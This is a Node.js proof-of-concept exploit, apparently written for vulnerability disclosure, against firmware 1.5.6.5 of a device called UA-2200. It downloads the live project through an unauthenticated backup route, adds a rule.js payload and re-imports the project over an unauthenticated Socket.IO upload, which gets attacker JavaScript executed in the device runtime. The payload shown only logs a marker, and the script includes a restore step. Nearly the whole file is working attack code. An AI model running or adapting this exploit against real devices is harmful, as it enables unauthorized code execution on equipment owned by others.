#!/usr/bin/env node
// UA-2200 1.5.6.5 - unauthenticated project import executes attacker JavaScript in the runtime.
//
// Run it with the firmware's own Node.js from /app/Web so that the vendored socket.io-client and
// socket.io-stream resolve, e.g. inside a rehost:
//     cd /app/Web && TARGET=http://<target> ./node poc.sh
//
// The script is non-destructive: it first downloads the live project through the vendor's own backup
// route and then re-imports that same project with an extra project/rule.js added, so the runtime
// project is replaced by an equivalent copy rather than being wiped.

var io = require('socket.io-client');
var ss = require('socket.io-stream');
var fs = require('fs');
var http = require('http');
var url = require('url');
var cp = require('child_process');

var TARGET = process.env.TARGET;
if (!TARGET) { console.log('set TARGET=http://<target>'); process.exit(2); }

var WORK = '/tmp/ua2200-f9';
try { cp.execSync('rm -rf ' + WORK); } catch (e) {}
fs.mkdirSync(WORK, { recursive: true });

function get(pathname, outFile) {
  return new Promise(function (resolve, reject) {
    var u = url.parse(TARGET + pathname);
    http.get({ host: u.hostname, port: u.port || 80, path: u.path, timeout: 60000 }, function (res) {
      var chunks = [];
      if (outFile) {
        var ws = fs.createWriteStream(outFile);
        res.pipe(ws);
        ws.on('finish', function () { resolve('saved ' + outFile); });
        ws.on('error', reject);
      } else {
        res.on('data', function (c) { chunks.push(c); });
        res.on('end', function () { resolve(Buffer.concat(chunks).toString()); });
      }
    }).on('error', reject);
  });
}

(async function () {
  // ---- step 0: back up the live project through the vendor route ----------------------------
  console.log('[0] downloading the live project (unauthenticated backup route)');
  await get('/CGI?RestApi=DownloadProjectFile&ParameterArray=');
  await get('/DownloadFile/Project__.tar', WORK + '/original.tar');
  console.log('    original.tar bytes=' + fs.statSync(WORK + '/original.tar').size);

  cp.execSync('cd ' + WORK + ' && tar -xf original.tar', { stdio: 'inherit' });
  if (!fs.existsSync(WORK + '/project')) { console.log('no project/ in the backup - aborting'); process.exit(3); }

  // the import aborts unless this file parses, so make sure it is present
  var cps = WORK + '/File/ComPortInterfaceSetting.json';
  if (!fs.existsSync(cps)) {
    fs.mkdirSync(WORK + '/File', { recursive: true });
    fs.writeFileSync(cps, '{"x":{"DevicePath":"/dev/ttyS0","BaudRate":9600,"DataBits":8,"Parity":"None","StopBits":1,"PollingRate":1000}}');
  }

  // ---- step 1: the payload -----------------------------------------------------------------
  fs.writeFileSync(WORK + '/project/rule.js',
    'try { console.log("UA2200-RULE-EXEC-PROOF"); } catch (e) {}\n' +
    'try { log("UA2200-RULE-EXEC-PROOF"); } catch (e) {}\n');
  cp.execSync('cd ' + WORK + ' && tar -cf poc.tar project File', { stdio: 'inherit' });
  console.log('[1] poc.tar bytes=' + fs.statSync(WORK + '/poc.tar').size +
              ' (original project + project/rule.js)');

  // ---- step 2: unauthenticated Socket.IO stream upload -------------------------------------
  var sock = io.connect(TARGET, { transports: ['websocket', 'polling'], reconnection: false });
  sock.on('connect_error', function (e) { console.log('connect_error ' + e); process.exit(1); });
  sock.on('connect', function () {
    console.log('[2] connected ' + sock.id + ' (no credentials supplied)');
    var stream = ss.createStream();
    ss(sock).emit('UploadFile', stream, { name: 'poc.tar' });
    fs.createReadStream(WORK + '/poc.tar').pipe(stream);
    sock.on('UploadFile', function (r) {
      console.log('    UploadFile -> ' + r);
      sock.disconnect();
      get('/CGI?RestApi=UpdateProjectFile&ParameterArray=').then(function (out) {
        console.log('[3] UpdateProjectFile -> ' + String(out).trim());
        console.log('[4] expected on the device: /app/runtime/project/rule.js exists, and the runtime');
        console.log('    log contains UA2200-RULE-EXEC-PROOF after the next runtime start.');
        console.log('    restore: re-upload ' + WORK + '/original.tar and call UpdateProjectFile again.');
        process.exit(0);
      }).catch(function (e) { console.log('trigger error ' + e); process.exit(4); });
    });
  });
  setTimeout(function () { console.log('timeout waiting for UploadFile'); process.exit(5); }, 40000);
})();
